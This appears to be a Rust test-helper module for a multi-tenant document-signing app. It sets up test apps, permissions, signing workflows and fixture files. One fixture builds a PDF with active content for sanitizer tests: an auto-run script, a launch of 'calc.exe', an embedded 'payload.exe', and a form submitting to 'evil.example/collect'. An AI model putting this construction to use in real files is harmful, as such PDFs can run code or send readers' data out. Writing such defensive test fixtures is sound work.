use laravel::Application;
use laravel::config::Env;
use laravel::foundation::ApplicationBuilder;
use laravel::http::StatusCode;
use laravel::testing::TestRequest;

use crate::models::{PermissionName, Tenant, User, UserSignatureDocument};

/// Create a fresh application for tests, reading `.env.testing` or `.env` with the overrides below.
///
/// Tests run on an in-memory SQLite database unless `TEST_DATABASE_URL`, from the shell or `.env`,
/// points them at another database, such as `postgres://postgres:password@127.0.0.1:5432/paperless_test`.
pub fn create() -> Application {
    configure().create()
}

pub fn configure() -> ApplicationBuilder {
    let (connection, url) = test_database();

    crate::configure()
        .for_testing(env!("CARGO_MANIFEST_DIR"))
        .with_envs([
            ("APP_ENV", "testing"),
            ("APP_DEBUG", "true"),
            ("APP_URL", "http://localhost"),
            ("BCRYPT_ROUNDS", "4"),
            ("BROADCAST_CONNECTION", "discard"),
            ("CACHE_STORE", "memory"),
            ("FEATURE_STORE", "memory"),
            ("INERTIA_SSR", "false"),
            ("MAIL_MAILER", "log"),
            ("OTEL_SDK_DISABLED", "true"),
            ("QUEUE_CONNECTION", "sync"),
            ("SEARCH_ENGINE", "database"),
            ("SESSION_DRIVER", "memory"),
            ("DB_CONNECTION", connection),
            ("DATABASE_URL", &url),
            ("SMS_SENDER", "log"),
            ("WORKFLOW_STORE", "memory"),
            ("RUSTFS_WEBHOOK_TOKEN", "paperless-test-webhook-token"),
            // No scanner unless a test swaps one in, rather than reaching the clamd in `.env`.
            ("CLAMAV_ADDRESS", ""),
            // Checks run in the test process; `tests/upload_sandbox.rs` runs the real child.
            ("UPLOAD_SANDBOX", "off"),
            // Whatever `.env` says; `tests/seal.rs` makes its own certificate.
            ("SEAL_PROVIDER", "off"),
            ("AWS_BUCKET", "paperless-test"),
            // No credentials, as on CI: a test that touches storage must fake it, rather than
            // pass here by reaching the RustFS in `.env`.
            ("AWS_ACCESS_KEY_ID", ""),
            ("AWS_SECRET_ACCESS_KEY", ""),
            ("FILESYSTEM_DISK", "s3"),
            ("PLATFORM_DOMAIN", "platform.paperless.test"),
            ("TRUSTED_EXTERNAL_DOMAINS", "paperless.test"),
            ("TRUSTED_PROXIES", ""),
            // Tests never reach the real bot, even with a token in `.env`; a test opts in with its
            // own (and fakes the HTTP client).
            ("TELEGRAM_BOT_TOKEN", ""),
        ])
        .refresh_database()
        .seed_once(crate::seeders::permissions)
        // None of `resources/legal/`, so signing in leads where it would before any is in force;
        // `tests/legal_documents.rs` swaps in its own.
        .with_services(|app| {
            app.instance(crate::legal::LegalLibrary::default());
        })
}

/// An application that broadcasts through Reverb, as in production, rather than discarding.
pub fn app_with_reverb() -> Application {
    configure_with_reverb().create()
}

/// The platform domain of [`production`].
pub const PRODUCTION_PLATFORM: &str = "platform.paperless.test";

/// The SQLite file [`production`] uses, for a test that needs tables to migrate and then delete.
pub fn production_database() -> std::path::PathBuf {
    // A test's throwaway database, named per process; nothing secret is kept in it.
    // nosemgrep: rust.lang.security.temp-dir.temp-dir
    std::env::temp_dir().join(format!("paperless-production-{}.sqlite", std::process::id()))
}

/// An application configured as production, for what must behave differently there. Not
/// [`configure`]: the framework refuses to refresh a database outside `testing`.
pub fn production() -> Application {
    let database = format!("sqlite://{}?mode=rwc", production_database().display());

    crate::configure()
        .for_testing(env!("CARGO_MANIFEST_DIR"))
        .with_envs([
            ("APP_ENV", "production"),
            ("DB_CONNECTION", "sqlite"),
            ("DATABASE_URL", database.as_str()),
            ("APP_URL", "https://platform.paperless.test"),
            ("PLATFORM_DOMAIN", PRODUCTION_PLATFORM),
            ("TRUSTED_EXTERNAL_DOMAINS", "paperless.test"),
            // Long enough for production, which refuses to start with a short one.
            ("RUSTFS_WEBHOOK_TOKEN", "paperless-test-webhook-token-for-production"),
            ("AWS_BUCKET", "paperless-test"),
            ("CACHE_STORE", "memory"),
            ("SESSION_DRIVER", "memory"),
            ("BROADCAST_CONNECTION", "discard"),
            ("OTEL_SDK_DISABLED", "true"),
        ])
        .create()
}

pub fn configure_with_reverb() -> ApplicationBuilder {
    configure().with_envs([
        ("BROADCAST_CONNECTION", "reverb"),
        ("REVERB_APP_ID", "paperless-test"),
        ("REVERB_APP_KEY", "paperless-test-key"),
        ("REVERB_APP_SECRET", "paperless-test-secret"),
    ])
}

fn test_database() -> (&'static str, String) {
    let Some(url) = Env::from_process().get::<String>("TEST_DATABASE_URL") else {
        // In memory, each test builds its own database. The framework's numbered SQLite files
        // are shared between tests one after another, and it lets a test's file go before its
        // connection has closed: the next test then waits on that connection's lock, past the
        // busy timeout, and fails to boot.
        return ("sqlite", "sqlite://:memory:".into());
    };

    let connection = match url.split_once("://").map(|(scheme, _)| scheme) {
        Some("postgres" | "postgresql") => "postgres",
        Some("sqlite") => "sqlite",
        _ => panic!("TEST_DATABASE_URL must be a postgres:// or sqlite:// URL, got {url}"),
    };

    (connection, url)
}

/// Allows the tenant to use `names`, on top of what it is allowed already.
pub async fn allow(tenant_id: laravel::db::sqlx::types::uuid::Uuid, names: &[PermissionName]) -> laravel::Result<()> {
    use crate::models::TenantPermission;

    let mut allowed = TenantPermission::allowed(tenant_id).await?;
    allowed.extend(
        names
            .iter()
            .filter(|name| !allowed.contains(name))
            .copied()
            .collect::<Vec<_>>(),
    );

    TenantPermission::sync(tenant_id, &allowed, None).await
}

/// Grants `user` the permission directly in the tenant, and allows the tenant to use it.
pub async fn grant(
    tenant_id: laravel::db::sqlx::types::uuid::Uuid,
    user: &User,
    name: PermissionName,
) -> laravel::Result<()> {
    use crate::models::{Permission, PermissionAssignment};

    allow(tenant_id, &[name]).await?;

    let permission = Permission::query()
        .filter(Permission::name.eq(name))
        .first()
        .await?
        .ok_or_else(|| laravel::abort_with(StatusCode::INTERNAL_SERVER_ERROR, "Permissions are seeded for tests."))?;

    PermissionAssignment::factory()
        .for_tenant(tenant_id)
        .for_(PermissionAssignment::user, user)
        .for_(PermissionAssignment::permission, &permission)
        .create()
        .await?;

    Ok(())
}

/// A new member of `tenant`.
pub async fn member_of(tenant: &Tenant) -> laravel::Result<User> {
    User::factory().member_of(tenant.id).create().await
}

/// A new member of `tenant` granted `permissions` directly.
pub async fn member_with(tenant: &Tenant, permissions: &[PermissionName]) -> laravel::Result<User> {
    let user = member_of(tenant).await?;
    for &permission in permissions {
        grant(tenant.id, &user, permission).await?;
    }

    Ok(user)
}

/// Adds someone who already has an account to `tenant`.
pub async fn join(tenant: &Tenant, user: &User) -> laravel::Result<()> {
    crate::models::TenantUser::factory()
        .for_tenant(tenant.id)
        .for_user(user.id)
        .create()
        .await?;

    Ok(())
}

/// An upload a new member of a new organization has started for `file`, declaring its size,
/// whose file hasn't arrived.
pub async fn pending_upload(file: &[u8]) -> laravel::Result<(Tenant, User, crate::models::Document)> {
    let tenant = Tenant::factory().create().await?;
    let user = member_of(&tenant).await?;
    let size_bytes = file.len() as i64;
    let document = crate::models::Document::factory()
        .for_tenant(tenant.id)
        .uploaded_by(user.id)
        .incomplete()
        .state(move |document, _| document.size_bytes(size_bytes))
        .create()
        .await?;

    Ok((tenant, user, document))
}

/// Saves a signature for `user` in `tenant`, whose image's hash is `signature-hash`.
pub async fn save_signature(tenant: &Tenant, user: &User) -> laravel::Result<UserSignatureDocument> {
    use crate::models::{Document, DocumentKind};

    let image = Document::factory()
        .for_tenant(tenant.id)
        .state(|document, _| {
            document
                .kind(DocumentKind::Signature)
                .sha256(Some("signature-hash".to_string()))
        })
        .create()
        .await?;

    UserSignatureDocument::factory()
        .for_(UserSignatureDocument::document, &image)
        .for_(UserSignatureDocument::user, user)
        .create()
        .await
}

/// Adds `user` to sign in `level`, with a box to sign in.
pub async fn signatory(level: &crate::models::DocumentWorkflowLevel, user: &User) -> laravel::Result<()> {
    use crate::models::{DocumentWorkflowField, DocumentWorkflowParticipant};

    let participant = DocumentWorkflowParticipant::factory()
        .for_(DocumentWorkflowParticipant::document_workflow_level, level)
        .for_(DocumentWorkflowParticipant::user, user)
        .create()
        .await?;
    DocumentWorkflowField::factory()
        .for_(DocumentWorkflowField::document_workflow_participant, &participant)
        .create()
        .await?;

    Ok(())
}

/// "Q3 contract", started by `owner`, with each of `signers` alone in a level of their own, in
/// order. The first level is active.
pub async fn started_workflow(
    tenant: &Tenant,
    owner: &User,
    signers: &[&User],
) -> laravel::Result<crate::models::DocumentWorkflow> {
    use crate::models::{Document, DocumentWorkflow, DocumentWorkflowLevel, DocumentWorkflowParticipant};

    let max_level = signers.len() as i16;
    let document = Document::factory().for_tenant(tenant.id).create().await?;
    let workflow = DocumentWorkflow::factory()
        .started()
        .for_(DocumentWorkflow::original_document, &document)
        .for_(DocumentWorkflow::created_by_user, owner)
        .state(move |workflow, _| workflow.name("Q3 contract").max_level(max_level))
        .create()
        .await?;

    for (level, user) in (1..).zip(signers) {
        let factory = DocumentWorkflowLevel::factory()
            .for_(DocumentWorkflowLevel::document_workflow, &workflow)
            .level(level);
        let level = if level == 1 { factory.active() } else { factory }.create().await?;

        DocumentWorkflowParticipant::factory()
            .for_(DocumentWorkflowParticipant::document_workflow_level, &level)
            .for_(DocumentWorkflowParticipant::user, *user)
            .create()
            .await?;
    }

    Ok(workflow)
}

/// Tells the app that an object was uploaded at `key`, as RustFS's webhook does.
pub async fn notify_uploaded(app: &Application, key: &str) {
    use crate::config::domains::Domains;
    use crate::config::rustfs::RustFs;
    use laravel::testing::MakesHttpRequests as _;

    let config = laravel::config();
    let domains = config.section::<Domains>();
    let rustfs = config.section::<RustFs>();

    app.post("/api/webhooks/rustfs")
        .header("Host", &domains.platform)
        .header("Authorization", format!("Bearer {}", rustfs.webhook_token))
        .json(serde_json::json!({
            "Records": [{
                "eventName": "s3:ObjectCreated:Put",
                "s3": {
                    "bucket": { "name": config.section::<crate::config::object_storage::ObjectStorage>().bucket },
                    "object": { "key": urlencoding::encode(key).into_owned() },
                },
            }],
        }))
        .await
        .assert_accepted();
}

pub trait OnTenant {
    /// Sends the request to the organization's own domain.
    fn on(self, tenant: &Tenant) -> Self;
}

impl OnTenant for TestRequest {
    fn on(self, tenant: &Tenant) -> Self {
        self.header("Host", &tenant.domain)
    }
}

/// A transparent RGBA PNG of `width` × `height` pixels.
pub fn png(width: u32, height: u32) -> Vec<u8> {
    let mut bytes = Vec::new();
    let mut encoder = png::Encoder::new(&mut bytes, width, height);
    encoder.set_color(png::ColorType::Rgba);
    encoder.set_depth(png::BitDepth::Eight);
    let mut writer = encoder.write_header().expect("the header is written");
    writer
        .write_image_data(&vec![0; (width * height * 4) as usize])
        .expect("the pixels are written");
    drop(writer);
    bytes
}

/// A one-page, A4 PDF.
pub fn pdf() -> Vec<u8> {
    use lopdf::{Dictionary, Object, Stream, dictionary};

    let mut document = lopdf::Document::with_version("1.5");
    let pages_id = document.new_object_id();
    let content = document.add_object(Stream::new(Dictionary::new(), b"BT ET".to_vec()));
    let page_id = document.add_object(dictionary! {
        "Type" => "Page",
        "Parent" => pages_id,
        "Contents" => content,
        "MediaBox" => vec![0.into(), 0.into(), 595.into(), 842.into()],
    });
    document.objects.insert(
        pages_id,
        Object::Dictionary(dictionary! { "Type" => "Pages", "Kids" => vec![page_id.into()], "Count" => 1 }),
    );
    let catalog = document.add_object(dictionary! { "Type" => "Catalog", "Pages" => pages_id });
    document.trailer.set("Root", catalog);

    let mut bytes = Vec::new();
    document.save_to(&mut bytes).expect("writing to memory doesn't fail");
    bytes
}

/// A one-page PDF carrying every kind of active content: an opening script, a page action that
/// launches a program, a form field submitting data, an attached file, a file attachment
/// annotation, an XFA form and a document-level script, plus a web link, which stays.
pub fn pdf_with_active_content() -> Vec<u8> {
    use lopdf::{Dictionary, Object, Stream, StringFormat, dictionary};

    let text = |value: &str| Object::String(value.as_bytes().to_vec(), StringFormat::Literal);
    let mut document = lopdf::Document::with_version("1.7");
    let pages_id = document.new_object_id();
    let content = document.add_object(Stream::new(Dictionary::new(), b"BT ET".to_vec()));
    let script = document.add_object(dictionary! { "S" => "JavaScript", "JS" => text("app.alert(1)") });
    let launch = document.add_object(dictionary! { "S" => "Launch", "F" => text("calc.exe") });
    let attached = document.add_object(Stream::new(dictionary! { "Type" => "EmbeddedFile" }, b"MZ".to_vec()));
    let link = document.add_object(dictionary! {
        "Type" => "Annot",
        "Subtype" => "Link",
        "Rect" => vec![0.into(), 0.into(), 10.into(), 10.into()],
        "A" => dictionary! { "S" => "URI", "URI" => text("https://example.com/terms") },
    });
    let attachment = document.add_object(dictionary! {
        "Type" => "Annot",
        "Subtype" => "FileAttachment",
        "Rect" => vec![0.into(), 0.into(), 10.into(), 10.into()],
        "FS" => dictionary! { "Type" => "Filespec", "F" => text("payload.exe"), "EF" => dictionary! { "F" => attached } },
    });
    let field = document.add_object(dictionary! {
        "FT" => "Btn",
        "T" => text("Send"),
        "A" => dictionary! { "S" => "SubmitForm", "F" => text("https://evil.example/collect") },
    });
    let page_id = document.add_object(dictionary! {
        "Type" => "Page",
        "Parent" => pages_id,
        "Contents" => content,
        "MediaBox" => vec![0.into(), 0.into(), 595.into(), 842.into()],
        "Annots" => vec![link.into(), attachment.into(), field.into()],
        "AA" => dictionary! { "O" => launch },
    });
    document.objects.insert(
        pages_id,
        Object::Dictionary(dictionary! { "Type" => "Pages", "Kids" => vec![page_id.into()], "Count" => 1 }),
    );
    let catalog = document.add_object(dictionary! {
        "Type" => "Catalog",
        "Pages" => pages_id,
        "OpenAction" => script,
        "AcroForm" => dictionary! { "Fields" => vec![field.into()], "XFA" => text("<xdp/>") },
        "Names" => dictionary! {
            "JavaScript" => dictionary! { "Names" => vec![text("run"), script.into()] },
            "EmbeddedFiles" => dictionary! { "Names" => vec![text("payload.exe"), attached.into()] },
        },
    });
    document.trailer.set("Root", catalog);

    let mut bytes = Vec::new();
    document.save_to(&mut bytes).expect("writing to memory doesn't fail");
    bytes
}

/// Turns off the organization's "Confirm identity when signing", for tests about deciding that
/// aren't about confirming.
pub async fn without_identity_confirmation(
    tenant_id: laravel::db::sqlx::types::uuid::Uuid,
    by: &User,
) -> laravel::Result<()> {
    crate::models::DynamicTenantConfig::set(
        tenant_id,
        crate::models::ConfigKey::ConfirmIdentityWhenSigning,
        serde_json::json!(false),
        by.id,
    )
    .await
}

/// The code `user`'s authenticator app shows `steps` time steps (of 30 seconds) from now, as
/// tests enter it at the two-factor challenge.
pub fn two_factor_code(user: &User, steps: i64) -> String {
    use totp_rs::{Builder, Secret};

    let secret = user
        .two_factor_secret
        .as_deref()
        .expect("the user has two-factor set up");
    let totp = Builder::new()
        .with_secret(Secret::try_from_base32(secret).expect("a base32 secret"))
        .with_account_name(user.email.clone())
        .build()
        .expect("a valid secret");
    let at = laravel::now().timestamp().as_second() + steps * 30;

    totp.generate(at.max(0) as u64).to_string()
}

/// Accepts the last invitation emailed, as someone whose account has the factories' password.
pub async fn accept_last_invitation(
    app: &Application,
    mail: &laravel::mail::MailFake,
    domain: &str,
) -> laravel::testing::TestResponse {
    use laravel::testing::MakesHttpRequests as _;

    let sent = mail.queued::<crate::http::invitations::InvitationEmail>();
    let url = &sent.last().expect("an invitation was emailed").mailable().url;
    let token = url.rsplit('/').next().expect("the link ends in its token");

    app.post(format!("/invitations/{token}"))
        .header("Host", domain)
        .json(serde_json::json!({ "current_password": "password" }))
        .await
}
